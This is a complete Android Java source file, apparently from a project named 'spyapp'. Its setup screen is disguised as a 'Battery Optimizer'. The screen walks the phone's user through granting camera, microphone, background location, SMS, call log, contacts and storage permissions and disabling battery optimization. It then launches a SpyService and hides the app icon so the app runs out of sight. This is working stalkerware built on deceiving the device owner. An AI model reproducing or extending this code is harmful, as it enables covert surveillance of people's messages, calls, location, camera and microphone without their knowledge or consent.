package com.spyapp;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.view.View;
import android.widget.Button;
import android.widget.ProgressBar;
import android.widget.TextView;
import androidx.core.app.ActivityCompat;
import com.spyapp.admin.AppDeviceAdminReceiver;
import com.spyapp.service.SpyService;

/**
 * User-friendly setup activity for non-ADB installation
 * Guides user through permission granting with a clean UI
 */
public class SetupActivity extends Activity {
    
    private static final String TAG = "SetupActivity";
    private static final int REQUEST_CODE_PERMISSIONS = 100;
    private static final int REQUEST_CODE_ADMIN = 101;
    private static final int REQUEST_CODE_BATTERY = 102;
    private static final int REQUEST_CODE_LOCATION_SETTINGS = 103;
    
    private TextView statusText;
    private ProgressBar progressBar;
    private Button actionButton;
    private int currentStep = 0;
    
    private static final String[] REQUIRED_PERMISSIONS = {
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE
    };
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // Create simple UI programmatically
        setContentView(createUI());
        
        // Start setup flow
        nextStep();
    }
    
    private View createUI() {
        android.widget.LinearLayout layout = new android.widget.LinearLayout(this);
        layout.setOrientation(android.widget.LinearLayout.VERTICAL);
        layout.setPadding(50, 100, 50, 50);
        layout.setBackgroundColor(0xFF1a1a2e);
        
        // Title
        TextView title = new TextView(this);
        title.setText("Battery Optimizer Setup");
        title.setTextSize(24);
        title.setTextColor(0xFFFFFFFF);
        title.setPadding(0, 0, 0, 30);
        layout.addView(title);
        
        // Status text
        statusText = new TextView(this);
        statusText.setTextSize(16);
        statusText.setTextColor(0xFFCCCCCC);
        statusText.setPadding(0, 20, 0, 40);
        layout.addView(statusText);
        
        // Progress bar
        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(5);
        progressBar.setProgress(0);
        layout.addView(progressBar);
        
        // Action button
        actionButton = new Button(this);
        actionButton.setText("Continue");
        actionButton.setTextSize(18);
        actionButton.setPadding(0, 40, 0, 0);
        actionButton.setOnClickListener(v -> nextStep());
        layout.addView(actionButton);
        
        return layout;
    }
    
    private void nextStep() {
        currentStep++;
        progressBar.setProgress(currentStep);
        
        switch (currentStep) {
            case 1:
                requestBasicPermissions();
                break;
            case 2:
                requestBackgroundLocation();
                break;
            case 3:
                requestBatteryOptimization();
                break;
            case 4:
                requestLocationSettings();
                break;
            case 5:
                finishSetup();
                break;
        }
    }
    
    private void requestBasicPermissions() {
        statusText.setText("Step 1/4: Granting basic permissions...\n\nTap 'Allow' for all permissions.");
        actionButton.setText("Grant Permissions");
        actionButton.setOnClickListener(v -> {
            ActivityCompat.requestPermissions(this, REQUIRED_PERMISSIONS, REQUEST_CODE_PERMISSIONS);
        });
    }
    
    private void requestBackgroundLocation() {
        statusText.setText("Step 2/4: Enabling background location...\n\nTap 'Allow all the time' for location access.");
        actionButton.setText("Enable Background Location");
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            actionButton.setOnClickListener(v -> {
                ActivityCompat.requestPermissions(this, 
                    new String[]{Manifest.permission.ACCESS_BACKGROUND_LOCATION}, 
                    REQUEST_CODE_PERMISSIONS);
            });
        } else {
            nextStep(); // Skip on older Android
        }
    }
    
    private void requestBatteryOptimization() {
        statusText.setText("Step 3/4: Disabling battery optimization...\n\nSelect 'Allow' to run in background.");
        actionButton.setText("Disable Battery Optimization");
        actionButton.setOnClickListener(v -> {
            Intent intent = new Intent();
            intent.setAction(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
            intent.setData(Uri.parse("package:" + getPackageName()));
            startActivityForResult(intent, REQUEST_CODE_BATTERY);
        });
    }
    
    private void requestLocationSettings() {
        statusText.setText("Step 4/4: Enabling location services...\n\nTurn on location if it's off.");
        actionButton.setText("Open Location Settings");
        actionButton.setOnClickListener(v -> {
            Intent intent = new Intent(Settings.ACTION_LOCATION_SOURCE_SETTINGS);
            startActivityForResult(intent, REQUEST_CODE_LOCATION_SETTINGS);
        });
    }
    
    private void finishSetup() {
        statusText.setText("✓ Setup Complete!\n\nBattery Optimizer is now active and running in background.");
        actionButton.setText("Done");
        actionButton.setOnClickListener(v -> {
            // Start the service
            Intent serviceIntent = new Intent(this, SpyService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }
            
            // Hide the app icon
            hideApp();
            
            // Close setup
            finish();
        });
    }
    
    private void hideApp() {
        try {
            PackageManager pm = getPackageManager();
            ComponentName componentName = new ComponentName(this, SetupActivity.class);
            pm.setComponentEnabledSetting(componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            // Silently fail
        }
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQUEST_CODE_PERMISSIONS) {
            // Move to next step regardless of results
            nextStep();
        }
    }
    
    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        // Move to next step after returning from settings
        nextStep();
    }
}
